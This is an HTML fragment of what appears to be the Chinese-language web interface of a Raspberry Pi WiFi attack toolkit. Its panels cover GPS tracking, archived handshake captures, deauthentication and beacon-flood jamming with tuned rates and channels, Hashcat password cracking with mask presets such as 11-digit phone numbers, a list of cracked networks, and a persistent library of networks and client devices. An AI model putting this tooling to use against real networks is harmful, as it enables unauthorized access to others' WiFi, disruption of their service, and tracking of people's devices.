        <span style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">每 3 秒刷新 · iPhone 优先，超时后自动落到 Android</span>
      </div>
      <div id="gps-active-box" style="display:grid;grid-template-columns:minmax(220px,1.2fr) minmax(260px,1fr);gap:14px;align-items:stretch;">
        <div style="border:1px solid var(--border);border-radius:12px;padding:16px;background:linear-gradient(135deg,rgba(34,211,238,0.10),rgba(59,130,246,0.06));">
          <div style="display:flex;align-items:center;gap:9px;margin-bottom:12px;">
            <span id="gps-active-dot" style="width:12px;height:12px;border-radius:50%;background:var(--text3);box-shadow:0 0 0 4px rgba(148,163,184,0.12);display:inline-block;"></span>
            <b id="gps-active-source" style="font-size:16px;">等待坐标</b>
            <span id="gps-active-badge" class="badge" style="margin-left:auto;background:rgba(148,163,184,0.16);color:var(--text2);">NO FIX</span>
          </div>
          <div id="gps-active-coords" style="font-family:var(--font-code);font-size:22px;line-height:1.35;letter-spacing:-0.02em;">-- , --</div>
          <div id="gps-active-meta" style="margin-top:10px;font-size:12px;color:var(--text2);line-height:1.8;">尚未收到任何定位数据</div>
        </div>
        <div style="border:1px solid var(--border);border-radius:12px;padding:16px;background:var(--bg3);">
          <div style="font-size:13px;font-weight:600;margin-bottom:10px;">选择与跌落策略</div>
          <div id="gps-priority" style="display:flex;flex-direction:column;gap:8px;font-size:13px;color:var(--text2);"></div>
          <div id="gps-mode-buttons" style="display:flex;gap:8px;flex-wrap:wrap;margin-top:12px;"></div>
          <div id="gps-reason" class="detail-note" style="margin-top:12px;line-height:1.7;"></div>
        </div>
      </div>
    </div>

    <div class="card">
      <div class="card-title">
        <span>上报源状态灯</span>
        <span style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">绿=采用/新鲜 · 蓝=待命 · 黄=保持或超时 · 灰=未连接</span>
      </div>
      <div id="gps-source-grid" style="display:grid;grid-template-columns:repeat(auto-fit,minmax(280px,1fr));gap:12px;"></div>
    </div>

    <div class="card">
      <div class="card-title">
        <span>FTW 观测中心同步</span>
        <span style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">Pi 负责边缘采集，FTW 负责汇聚、轨迹和扫描批次观测</span>
      </div>
      <div id="edge-sync-box" style="display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:12px;">
        <div style="border:1px solid var(--border);border-radius:12px;padding:13px;background:var(--bg3);">
          <div style="font-size:12px;color:var(--text3);margin-bottom:8px;">中心链路</div>
          <div style="display:flex;gap:14px;flex-wrap:wrap;font-size:13px;">
            <span><i id="edge-lan-dot" style="display:inline-block;width:9px;height:9px;border-radius:50%;background:var(--text3);margin-right:6px;"></i>内网</span>
            <span><i id="edge-wan-dot" style="display:inline-block;width:9px;height:9px;border-radius:50%;background:var(--text3);margin-right:6px;"></i>外网</span>
            <span><i id="edge-sync-dot" style="display:inline-block;width:9px;height:9px;border-radius:50%;background:var(--text3);margin-right:6px;"></i><span id="edge-sync-text">同步状态未知</span></span>
          </div>
          <div id="edge-sync-meta" style="margin-top:9px;font-size:11px;color:var(--text3);line-height:1.7;">等待 edge agent 上报。</div>
        </div>
        <div style="border:1px solid var(--border);border-radius:12px;padding:13px;background:var(--bg3);display:flex;flex-direction:column;gap:9px;justify-content:center;">
          <div style="font-size:12px;color:var(--text3);">观测页面</div>
          <div style="display:flex;gap:8px;flex-wrap:wrap;">
            <a id="edge-lan-link" class="btn btn-sm" target="_blank" rel="noreferrer" style="text-decoration:none;pointer-events:none;opacity:.5;">内网观测中心</a>
            <a id="edge-wan-link" class="btn btn-sm" target="_blank" rel="noreferrer" style="text-decoration:none;pointer-events:none;opacity:.5;">外网观测中心</a>
          </div>
        </div>
      </div>
    </div>

    <div class="card">
      <div class="card-title">
        <span>最近非周期协议事件</span>
        <button class="btn btn-ghost btn-sm" onclick="refreshGps()" style="margin-left:auto;">立即刷新</button>
      </div>
      <div id="gps-events" style="display:flex;flex-direction:column;gap:7px;"></div>
      <div class="detail-note" style="margin-top:12px;line-height:1.75;">
        Android GPSLogger 的 15 秒周期坐标不写入事件流，避免刷屏；这里保留 iPhone OwnTracks 的位置、status、异常报文和来源切换记录。
      </div>
    </div>

    <div class="card">
      <div class="card-title"><span>局域网设备直报开关</span></div>
      <div style="display:flex;gap:16px;align-items:flex-start;justify-content:space-between;flex-wrap:wrap;">
        <div class="detail-note" style="margin:0;max-width:760px;line-height:1.75;">
          开启后，iPhone/Android 可把下面的 Pi 局域网地址作为上报入口；FTW 链路健康时实时转发到中心，FTW 不可达时先写入 Pi，恢复后自动补传。关闭后 Pi 拒绝设备直接 POST，只从 FTW 拉取中心快照。
        </div>
        <label style="display:inline-flex;align-items:center;gap:9px;font-size:13px;font-weight:700;cursor:pointer;user-select:none;">
          <input id="direct-ingest-toggle" type="checkbox" checked onchange="setDirectIngest(this.checked)" style="width:18px;height:18px;accent-color:#22d3ee;cursor:pointer;" />
          <span id="direct-ingest-label">开启</span>
        </label>
      </div>
      <div id="gps-endpoint-box" style="margin-top:12px;font-family:var(--font-code);font-size:13px;background:var(--bg3);border:1px solid var(--border);border-radius:8px;padding:11px 12px;word-break:break-all;">
        POST <span id="gps-endpoint">http://&lt;Pi-IP&gt;:8000/api/location</span>
      </div>
      <div id="direct-ingest-msg" class="detail-note" style="margin-top:8px;color:var(--text3);"></div>
      <div class="detail-note" style="margin-top:10px;line-height:1.75;">
        当前为可信内网 HTTP 明文配置；外网设备应直接使用 FTW HTTPS 入口，不能把 Pi 的 8000 端口直接映射到公网。手机地图上的本地位置持续刷新，也不代表 App 正在向服务端发布坐标；OwnTracks 会按监控模式、位移阈值和时间间隔触发上报。
      </div>
    </div>
  </div>

  <!-- 资产面板 -->
  <div id="panel-assets" class="panel">
    <div class="card">
      <div class="card-title">
        <span>捕获文件资产</span>
        <span style="margin-left:auto; font-size:12px; color:var(--text2); font-weight:normal;">抓包和哈希文件自动归档，可离线手动跑 Hashcat</span>
      </div>
      <div style="display:flex; gap:12px; align-items:center; margin-bottom:16px;">
        <button class="btn btn-ghost btn-sm" onclick="loadAssets()">刷新列表</button>
        <span style="color:var(--text2); font-size:12px;">.cap = 原始抓包 / .hc22000 = Hashcat 哈希</span>
      </div>
      <div id="assets-list">
        <div class="empty-state">
          <div class="icon">📁</div>
          <div>暂无资产文件，攻击成功后自动归档</div>
        </div>
      </div>
    </div>
  </div>

  <!-- 实验室面板 -->
  <div id="panel-lab" class="panel">
    <div class="card">
      <div class="card-title">
        <span>实验室 · 能力卡片</span>
        <span style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">选择一项能力进入独立操作界面</span>
      </div>
      <div style="font-size:12px;color:var(--text2);line-height:1.7;margin-bottom:12px;">
        每张卡片对应一种无凭据能力。卡片上标注功能、目标要求和实现状态；点击后只显示该能力需要的参数、按钮和结果面板。参数名悬停可查看取值建议与限制；Beacon Flood 不需要目标 AP。
      </div>
      <div id="lab-cards" style="display:grid;grid-template-columns:repeat(auto-fill,minmax(240px,1fr));gap:12px;"></div>
    </div>

    <div id="lab-detail" class="card" style="display:none;">
      <div class="card-title">
        <button class="btn btn-ghost btn-sm" onclick="closeLabDetail()" style="margin-right:8px;" title="返回能力卡片列表；检测运行中不可返回">← 返回能力列表</button>
        <span id="lab-detail-title">能力</span>
        <span id="lab-detail-state" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;"></span>
      </div>
      <div id="lab-detail-desc" class="detail-note" style="line-height:1.75;"></div>
      <div id="lab-detail-meta" style="font-size:12px;color:var(--text2);line-height:1.8;margin-top:8px;"></div>

      <div style="display:flex;gap:10px;align-items:flex-end;flex-wrap:wrap;margin-top:14px;">
        <div id="lab-field-target" style="flex:1;min-width:280px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="从扫描结果选择目标 AP，用于自动带出 BSSID、信道和 SSID。Deauth/Disassoc 等定向帧必须选；Beacon Flood 不需要目标 AP。">目标 AP</span> <span id="lab-target-req" style="font-size:11px;color:#f87171;">必选</span></div>
          <select id="lab-target" onchange="onLabTargetChange()" style="width:100%;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 11px;font-size:13px;" title="目标 AP；Beacon Flood 不需要此项">
            <option value="">先扫描，或手动选择 AP</option>
          </select>
        </div>
        <div id="lab-field-assess-engine" style="display:none;min-width:220px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="长帧 1Mbps + pcap_inject 是当前 MT7612U 实测发射率最高的模式；CTS/RTS 依赖目标设备遵守 NAV，本实验室 AP 未响应 NAV；Beacon 只用于对比。">压制方式</span></div>
          <select id="lab-assess-engine" style="width:100%;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 10px;font-size:12px;" title="选择占空比压制方式">
            <option value="data" selected>长帧 1Mbps（最高占空）</option>
            <option value="cts">CTS-NAV</option>
            <option value="rts">RTS-NAV（打目标 AP）</option>
            <option value="mdk4">Beacon Flood（对比）</option>
          </select>
        </div>
        <div id="lab-field-assess-bssid" style="display:none;flex:1;min-width:280px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="同信道评估的目标 AP BSSID。可手动填写扫描列表里没有的 AP；留空则只统计该信道的 Beacon，不做 AP 存活判定。">评估目标 BSSID</span> <span style="font-size:11px;color:var(--text3);">可选 / 可手填</span></div>
          <input id="lab-assess-bssid" type="text" placeholder="如 9C:9D:7E:7D:70:E3；留空只统计信道" style="width:100%;box-sizing:border-box;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 11px;font-size:13px;" title="目标 AP BSSID，可手填">
        </div>
        <div id="lab-field-sta" style="min-width:230px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="从目标 AP 的关联客户端里选择；广播帧可留空。Deauth、Disassoc、CSA Action、BAR/BA 等定向帧建议指定 STA。">目标 STA</span> <span id="lab-sta-req" style="font-size:11px;color:var(--text3);">可选</span></div>
          <select id="lab-sta" style="width:230px;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 11px;font-size:12px;" title="目标客户端 MAC；留空表示广播">
            <option value="">广播（留空）</option>
          </select>
        </div>
        <div id="lab-field-ssid" style="flex:1;min-width:240px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="留空时使用目标 AP 的 SSID；填了就用这里覆盖。Beacon Flood 使用下方独立的 SSID 列表。">SSID</span></div>
          <input id="lab-ssid" type="text" placeholder="留空使用目标 AP 的 SSID" style="width:100%;box-sizing:border-box;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 11px;font-size:13px;" title="留空使用目标 AP 的 SSID">
        </div>
        <div id="lab-field-channel" style="min-width:220px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="单射频一次只能在一个信道发射。选择“随机信道”时每次启动随机选一个非 DFS 信道；不是所有信道同时发射。2.4G 建议 1 / 6 / 11；5G 非 DFS 36 / 40 / 44 / 48 / 149 / 153 / 157 / 161 / 165。">信道</span></div>
          <div style="display:flex;gap:7px;align-items:center;">
            <select id="lab-channel" style="width:108px;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 10px;font-size:13px;" title="选择注入信道" onchange="clearFloodPreset()">
              <option value="6">CH6</option>
            </select>
            <button type="button" id="lab-dfs-toggle" class="flood-preset" onclick="toggleLabDfs()" title="打开后信道列表包含 52–64、100–144 的 DFS 信道">DFS 52–144 · 开</button>
          </div>
          <div id="lab-channel-hint" style="font-size:11px;color:var(--text3);margin-top:5px;line-height:1.5;">2.4G：1 / 6 / 11 · 5G：36 / 149</div>
        </div>
        <div id="lab-field-seconds" style="min-width:100px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="客户端需要跨多轮扫描才能缓存全部伪造 AP。默认 300 秒；可手动输入 5–3600 秒，长任务建议用下方的停止按钮结束。">持续</span></div>
          <input id="lab-seconds" type="number" min="5" max="3600" value="300" style="width:88px;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 10px;font-size:13px;" title="5–3600 秒；默认 300 秒" oninput="clearFloodPreset()"> 秒
        </div>
      </div>

      <div id="lab-field-flood" style="display:none;margin-top:12px;padding:12px;border:1px solid var(--border);border-radius:8px;background:var(--bg3);">
        <div style="margin-bottom:11px;">
          <div style="font-size:12px;color:var(--text2);margin-bottom:7px;"><span class="lab-tip" data-tip="点击场景预设会一次性填入 SSID 列表、信道、发送速率、随机 BSSID 和持续时间；填入后仍可手动修改。默认使用“压力 · 2.4G · 500”，可在上方切换轻量场景。">场景预设</span></div>
          <div id="lab-flood-presets" style="display:flex;gap:8px;flex-wrap:wrap;"></div>
          <div id="lab-flood-preset-hint" style="font-size:11px;color:var(--text3);margin-top:7px;line-height:1.6;">选择场景后自动填入参数；也可以直接编辑下方字段。</div>
        </div>
        <div style="display:flex;gap:12px;align-items:flex-end;flex-wrap:wrap;margin-bottom:12px;padding:10px;border:1px solid var(--border);border-radius:8px;background:var(--bg2);">
          <div style="min-width:120px;">
            <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="生成 1–2000 个不重复的随机 WiFi 名称；每次点击重新生成。也可点右侧“公开库 SSID”导入真实采样名称。">SSID 数量</span></div>
            <input id="lab-random-count" type="number" min="1" max="2000" value="500" style="width:104px;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 10px;font-size:13px;" title="生成 1–2000 个随机 SSID">
            <div style="display:flex;gap:5px;margin-top:5px;">
              <button type="button" class="flood-preset" onclick="setFloodCount(300)" title="载入 300 个公开库 SSID">300</button>
              <button type="button" class="flood-preset" onclick="setFloodCount(500)" title="载入 500 个公开库 SSID">500</button>
              <button type="button" class="flood-preset" onclick="setFloodCount(1000)" title="载入 1000 个公开库 SSID">1000</button>
            </div>
          </div>
          <button type="button" class="btn" onclick="generateRandomSSIDsFromUI()" style="padding:9px 14px;" title="按上面的数量重新生成一批随机 WiFi 名称">生成随机 SSID</button>
          <button type="button" class="btn" id="lab-public-ssids" onclick="loadPublicSSIDs(false)" style="padding:9px 14px;" title="从随包携带的公开 WiFi 数据集导入真实 SSID（WiGLE / Kaggle）">公开库 SSID</button>
          <button type="button" class="btn" id="lab-import-real" onclick="importRealSSIDs(false)" style="padding:9px 14px;" title="从本机历史扫描和当前扫描结果里导入 SSID">本机扫描 SSID</button>
          <div style="min-width:170px;">
            <div style="font-size:12px;color:var(--text2);margin-bottom:5px;">持续时间快捷</div>
            <div style="display:flex;gap:6px;">
              <button type="button" class="flood-preset" onclick="setFloodDuration(30)" title="发送 30 秒">30s</button>
              <button type="button" class="flood-preset" onclick="setFloodDuration(60)" title="发送 60 秒">60s</button>
              <button type="button" class="flood-preset" onclick="setFloodDuration(120)" title="发送 120 秒">120s</button>
              <button type="button" class="flood-preset" onclick="setFloodDuration(300)" title="发送 300 秒">300s</button>
              <button type="button" class="flood-preset" onclick="setFloodDuration(600)" title="发送 600 秒">600s</button>
            </div>
          </div>
          <div id="lab-random-hint" style="font-size:11px;color:var(--text3);line-height:1.5;flex:1;min-width:240px;">默认从公开 WiFi 数据集（WiGLE / Kaggle）导入真实 SSID；也可导入本机扫描结果或生成随机名称。</div>
        </div>
        <div style="display:flex;gap:12px;align-items:flex-end;flex-wrap:wrap;margin-bottom:12px;">
          <div style="min-width:260px;">
            <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="Scapy：应用内构造并逐帧统计，BSSID 每个 SSID 固定，适合精确核对帧内容和发送计数。mdk4：调用系统 mdk4 的 Beacon Flood 引擎，BSSID 逐包变化、发送速率更接近真实攻击工具，适合验证客户端列表可见性。两种引擎都写在同一个 wlan1mon 空口。">发送引擎</span></div>
            <select id="lab-flood-engine" style="min-width:250px;background:var(--bg2);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 11px;font-size:13px;" title="Scapy：固定 BSSID、可逐帧核对；mdk4：系统 mdk4 引擎、BSSID 逐包变化">
              <option value="scapy">Scapy（应用内构造，固定 BSSID）</option>
              <option value="mdk4" selected>mdk4（系统引擎，逐包随机 BSSID）</option>
            </select>
            <div style="font-size:11px;color:var(--text3);margin-top:5px;line-height:1.5;">Scapy 可逐帧核对；mdk4 更接近真实工具行为</div>
          </div>
        </div>
        <div style="display:flex;gap:12px;align-items:flex-end;flex-wrap:wrap;">
          <div style="flex:1;min-width:300px;">
            <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="每行一个，或用逗号分隔。500 个 SSID 约 20 秒能让外部扫描器累积到 280+ 个；1000 个适合长时间压制。">SSID 列表</span></div>
            <textarea id="lab-flood-ssids" rows="6" placeholder="FreeWiFi,Airport_WiFi,AirWave-Lab" style="width:100%;box-sizing:border-box;background:var(--bg2);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 11px;font-size:13px;resize:vertical;" title="逗号或换行分隔的 SSID 列表；默认 500 个公开库真实名称，建议 300–1000 个" oninput="clearFloodPreset()"></textarea>
          </div>
          <div style="min-width:210px;">
            <div style="font-size:12px;color:var(--text2);margin-bottom:5px;"><span class="lab-tip" data-tip="Scapy 复用 L2 socket 后实测约 210 fps；mdk4 实测约 300–800 fps。建议 800–1000 帧/秒，设得过高只会增加排队和丢帧。">发送速率</span></div>
            <input id="lab-flood-rate" type="number" min="10" max="1000" value="1000" style="width:92px;background:var(--bg2);border:1px solid var(--border);color:var(--text);border-radius:8px;padding:9px 10px;font-size:13px;" title="建议 800–1000 帧/秒；Scapy 实测约 210 fps，mdk4 实测约 370–800 fps（以实际 fps 为准）" oninput="clearFloodPreset()"> 帧/秒
            <div style="font-size:11px;color:var(--text3);margin-top:5px;line-height:1.5;">建议 800–1000；Scapy 实测 210 fps，mdk4 实测 300–800 fps</div>
          </div>
          <label style="display:flex;align-items:center;gap:7px;font-size:13px;color:var(--text2);padding-bottom:9px;cursor:pointer;" title="勾选后每帧生成不同的 02:xx:xx:xx:xx:xx 本地管理地址">
            <input id="lab-flood-random" type="checkbox" checked style="width:16px;height:16px;accent-color:var(--accent);cursor:pointer;" onchange="clearFloodPreset()">
            <span class="lab-tip" data-tip="勾选后每个 Beacon 使用不同的本地管理 BSSID（02:xx:xx:xx:xx:xx）；关闭则使用目标 AP 的 BSSID，未选目标 AP 时用固定 02:00:00:00:00:01。">随机 BSSID</span>
          </label>
        </div>
      </div>

      <div style="display:flex;gap:12px;align-items:center;flex-wrap:wrap;margin-top:14px;">
        <button id="lab-btn" class="btn btn-primary" onclick="startLab()" title="开始当前能力；运行中会锁定按钮，结束后查看实时计数和结果评估">开始检测</button>
        <button id="lab-stop-btn" class="btn" onclick="stopLab()" style="display:none;" title="停止当前实验室任务，保留已发送计数和样本">停止</button>
        <span id="lab-detail-hint" style="font-size:12px;color:var(--text3);"></span>
      </div>

      <div id="lab-status" class="status-box status-idle" style="margin-top:12px;"><span>选择能力后开始</span></div>
      <div id="lab-progress-wrap" style="display:none;height:6px;background:var(--bg3);border-radius:999px;overflow:hidden;margin-top:10px;">
        <div id="lab-progress-bar" style="height:100%;width:0%;background:linear-gradient(90deg,#22d3ee,#3b82f6);transition:width .3s;"></div>
      </div>
      <div id="lab-summary" style="font-size:12px;color:var(--text2);line-height:1.9;margin-top:10px;"></div>
      <div id="lab-assessment" style="margin-top:10px;"></div>
      <div id="lab-frames" style="margin-top:10px;"></div>
      <div id="lab-events" style="margin-top:10px;"></div>
      <div id="lab-txlog" style="margin-top:10px;"></div>
      <div id="lab-responses" style="margin-top:10px;"></div>
    </div>
    <div class="card">
      <div class="card-title">无凭据能力矩阵</div>
      <div id="lab-matrix"></div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>PHY 带宽测试 · F05 / F06</span>
        <span style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">实测 width / center / pps</span>
      </div>
      <div class="detail-note" style="line-height:1.75;">
        依次把 monitor 切到 HT20、HT40、VHT20、VHT40、VHT80，读回 <code>iw dev info</code> 的真实宽度和中心频率，再发固定数量 Probe Request，记录发送成功率、pps 和 raw Mbps。
        这组数据证明本机 MT7612U 的射频宽度和发射链路；端到端 TCP 吞吐还需要 AP+STA 关联后跑 iperf3。
        测试会临时占用 <code>wlan1mon</code>，结束后自动恢复到测试前信道，扫描/注入期间不能运行。
      </div>
      <div id="radar-lab" style="font-size:12px;color:var(--text2);line-height:1.7;margin-top:10px;">雷达检测：读取中…</div>
      <div style="display:flex;gap:10px;align-items:center;flex-wrap:wrap;margin-top:12px;">
        <label style="font-size:12px;color:var(--text2);">信道
          <input id="phy-channel" type="number" min="1" max="196" value="36" style="width:70px;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:6px;padding:7px 8px;margin:0 4px;">
        </label>
        <label style="font-size:12px;color:var(--text2);">每模式帧数
          <input id="phy-frames" type="number" min="50" max="2000" value="300" style="width:78px;background:var(--bg3);border:1px solid var(--border);color:var(--text);border-radius:6px;padding:7px 8px;margin:0 4px;">
        </label>
        <button id="phy-btn" class="btn btn-primary" onclick="startPhyTest()" title="依次切换 HT20/HT40/VHT20/VHT40/VHT80，读回实际带宽和中心频率，并发送固定帧数；运行中不可重复启动">开始 PHY 测试</button>
        <span style="font-size:12px;color:var(--text2);">默认 CH36；建议 5G 非 DFS 信道</span>
      </div>
      <div id="phy-status" class="status-box status-idle" style="margin-top:12px;"><span>尚未运行</span></div>
      <div id="phy-summary" style="font-size:12px;color:var(--text2);line-height:1.9;margin-top:10px;"></div>
      <div id="phy-results" style="margin-top:10px;"></div>
    </div>
  </div>

  <!-- 攻击面板 -->
  <div id="panel-attack" class="panel">
    <div class="card">
      <div class="card-title">攻击目标</div>
      <div id="attack-target" style="margin-bottom:16px; color:var(--text2);">
        尚未选择目标，请在「扫描」页面点击 AP 的「攻击」按钮
      </div>
      <div id="attack-status" class="status-box status-idle">
        <span>等待开始</span>
      </div>
      <div style="display:flex; gap:12px; margin-top:16px;">
        <button id="attack-btn" class="btn btn-primary" onclick="startAttack()" disabled>开始攻击</button>
      </div>
    </div>

    <div class="card">
      <div class="card-title">破解参数</div>
      <div class="form-grid">
        <div class="form-group">
          <label>攻击模式</label>
          <select id="attack-mode" onchange="onAttackModeChange()">
            <option value="mask">掩码暴力 (-a 3)</option>
            <option value="dict">字典攻击 (-a 0)</option>
            <option value="hybrid6">字典 + 掩码 (-a 6)</option>
            <option value="hybrid7">掩码 + 字典 (-a 7)</option>
          </select>
        </div>
        <div class="form-group">
          <label>哈希模式 (-m)</label>
          <input id="attack-hashmode" value="22000">
        </div>
      </div>

      <div id="mask-group">
        <div class="form-grid" style="margin-top:16px;">
          <div class="form-group">
            <label>掩码预设</label>
            <select id="attack-mask-preset" onchange="applyAttackMaskPreset()">
              <option value="">自定义</option>
              <option value="?d?d?d?d?d?d?d?d">8位纯数字</option>
              <option value="?l?l?l?l?l?l?l?l">8位小写字母</option>
              <option value="?l?l?l?l?l?l?l?d">8位小写+数字</option>
              <option value="?u?l?l?l?l?l?l?d">8位首大写+小写+数字</option>
              <option value="?h?h?h?h?h?h?h?h">8位十六进制</option>
              <option value="?d?d?d?d?d?d?d?d?d?d?d">手机号 11 位</option>
            </select>
          </div>
          <div class="form-group">
            <label>掩码</label>
            <input id="attack-mask" value="?d?d?d?d?d?d?d?d">
          </div>
          <div class="form-group full">
            <label>自定义字符集 (-1，可留空)</label>
            <input id="attack-charset" placeholder="例如 ?l?d?s">
          </div>
        </div>
      </div>

      <div id="dict-group" style="display:none; margin-top:16px;">
        <div class="form-grid">
          <div class="form-group">
            <label>字典文件（位于 Windows wordlists 目录）</label>
            <div style="display:flex; gap:8px;">
              <select id="attack-dict" style="flex:1;"></select>
              <button class="btn btn-ghost btn-sm" onclick="loadWordlists()">刷新</button>
            </div>
          </div>
          <div class="form-group">
            <label>按长度预切分（可选，跑得更快）</label>
            <div style="display:flex; gap:8px; align-items:center;">
              <input id="dict-len" type="number" value="8" style="width:72px;">
              <select id="dict-charset" style="flex:1;">
                <option value="digit">纯数字</option>
                <option value="lower">纯小写</option>
                <option value="lower_digit">小写+数字</option>
                <option value="upper_lower_digit">大小写+数字</option>
                <option value="lower_upper_digit_symbol">含符号</option>
                <option value="any">不限字符</option>
              </select>
            </div>
          </div>
        </div>
        <div style="margin-top:12px; display:flex; gap:12px; align-items:center; flex-wrap:wrap;">
          <button class="btn btn-ghost btn-sm" onclick="filterWordlist()">预切分并应用</button>
          <span id="dict-filter-info" style="font-size:12px; color:var(--text2);"></span>
        </div>
      </div>

      <div class="form-grid" style="margin-top:16px;">
        <div class="form-group">
          <label>负载类型 (-w)</label>
          <select id="attack-workload">
            <option value="1">1 低（桌面不卡）</option>
            <option value="2" selected>2 经济</option>
            <option value="3">3 默认</option>
            <option value="4">4 极限（GPU 满载）</option>
          </select>
        </div>
        <div class="form-group">
          <label>设备类型 (-D)</label>
          <select id="attack-device">
            <option value="1">1 CPU</option>
            <option value="2" selected>2 GPU (CUDA)</option>
            <option value="3">3 GPU (OpenCL)</option>
            <option value="0">0 自动</option>
          </select>
        </div>
        <div class="form-group">
          <label>其他</label>
          <label style="display:flex;align-items:center;gap:8px;cursor:pointer;padding-top:6px;">
            <input type="checkbox" id="attack-force" checked style="width:auto;">
            <span style="font-size:12px;color:var(--text2);">--force（忽略告警，SSH 非交互会话必需）</span>
          </label>
        </div>
      </div>
      <div id="attack-progress" style="display:none; margin-top:16px;">
        <div class="progress-bar"><div class="fill" id="attack-progress-fill" style="width:0%"></div></div>
        <div id="attack-progress-text" style="font-size:12px;color:var(--text2);margin-top:6px;font-family:var(--font-code);"></div>
      </div>
    </div>

    <div class="card">
      <div class="card-title">实时日志</div>
      <div id="attack-log" class="log-box">等待攻击开始...</div>
    </div>
    <div id="attack-result"></div>
  </div>

  <!-- 已知 WiFi 面板 -->
  <div id="panel-known" class="panel">
    <div class="card">
      <div class="card-title">已破解 WiFi 列表</div>
      <div id="known-list" class="known-grid"></div>
    </div>
  </div>

  <!-- WiFi 资源库 -->
  <div id="panel-library" class="panel">
    <div class="card">
      <div class="card-title">
        <span>WiFi 资源库</span>
        <span id="lib-updated" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">永久保存 · 按 BSSID 查询</span>
      </div>
      <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;margin-bottom:14px;">
        <input id="lib-q" placeholder="输入 BSSID 或 SSID，例如 9C:9D:7E:7D:70:E3" style="flex:1;min-width:220px;padding:10px 12px;background:var(--bg2);border:1px solid var(--border);border-radius:8px;color:var(--text);font-family:var(--font-code);">
        <button class="btn btn-primary" onclick="loadLibrary()">查询</button>
        <button class="btn btn-ghost" onclick="exportLibrary()">导出库</button>
        <button class="btn btn-ghost" onclick="document.getElementById('lib-file').click()">导入别人的库</button>
        <input type="file" id="lib-file" accept=".json,application/json" style="display:none" onchange="importLibrary(this)">
      </div>
      <div id="lib-status" style="font-size:12px;color:var(--text2);margin-bottom:10px;"></div>
      <div id="lib-viewbar" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:10px;">
        <span style="font-size:11px;color:var(--text3);">视图</span>
        <button id="lib-view-cards" class="btn btn-sm btn-primary" onclick="setLibView('cards')">热点视图</button>
        <button id="lib-view-topo" class="btn btn-sm btn-ghost" onclick="setLibView('topology')">设备拓扑</button>
        <button id="lib-view-overview" class="btn btn-sm btn-ghost" onclick="setLibView('overview')">总览Venn</button>
        <span style="margin-left:auto;font-size:11px;color:var(--text3);">信号
          <span style="color:#22c55e;">● 强 ≥-55</span>
          <span style="color:#eab308;margin-left:6px;">● 普通 -55~-70</span>
          <span style="color:#ef4444;margin-left:6px;">● 弱 -70~-85</span>
          <span style="color:#6b7280;margin-left:6px;">● 很弱 &lt;-85</span>
        </span>
      </div>
      <div id="topo-modebar" style="display:none;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:12px;">
        <span style="font-size:11px;color:var(--text3);">拓扑视角</span>
        <button id="topo-mode-ap" class="btn btn-sm btn-ghost" onclick="setTopoMode('ap')">热点为中心</button>
        <button id="topo-mode-device" class="btn btn-sm btn-ghost" onclick="setTopoMode('device')">设备为中心</button>
      </div>
      <div id="lib-sortbar" style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:12px;">
        <span style="font-size:11px;color:var(--text3);">排序</span>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="first_seen" data-label="首次发现" onclick="setLibSort('first_seen')">首次发现</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="last_seen" data-label="最近发现" onclick="setLibSort('last_seen')">最近发现</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="scan_count" data-label="扫描次数" onclick="setLibSort('scan_count')">扫描次数</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="best_rssi" data-label="信号强度" onclick="setLibSort('best_rssi')">信号强度</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="auth_mode" data-label="加密方式" onclick="setLibSort('auth_mode')">加密方式</button>
        <button class="btn btn-sm btn-ghost lib-sort" data-field="client_count" data-label="在线用户数" onclick="setLibSort('client_count')">在线用户数</button>
      </div>
      <div id="lib-list"></div>
    </div>
    <div class="card">
      <div class="card-title">
        <span>设备档案</span>
        <span id="lib-device-count" style="margin-left:auto;font-size:12px;color:var(--text2);font-weight:normal;">0 台</span>
      </div>
      <div style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:10px;">
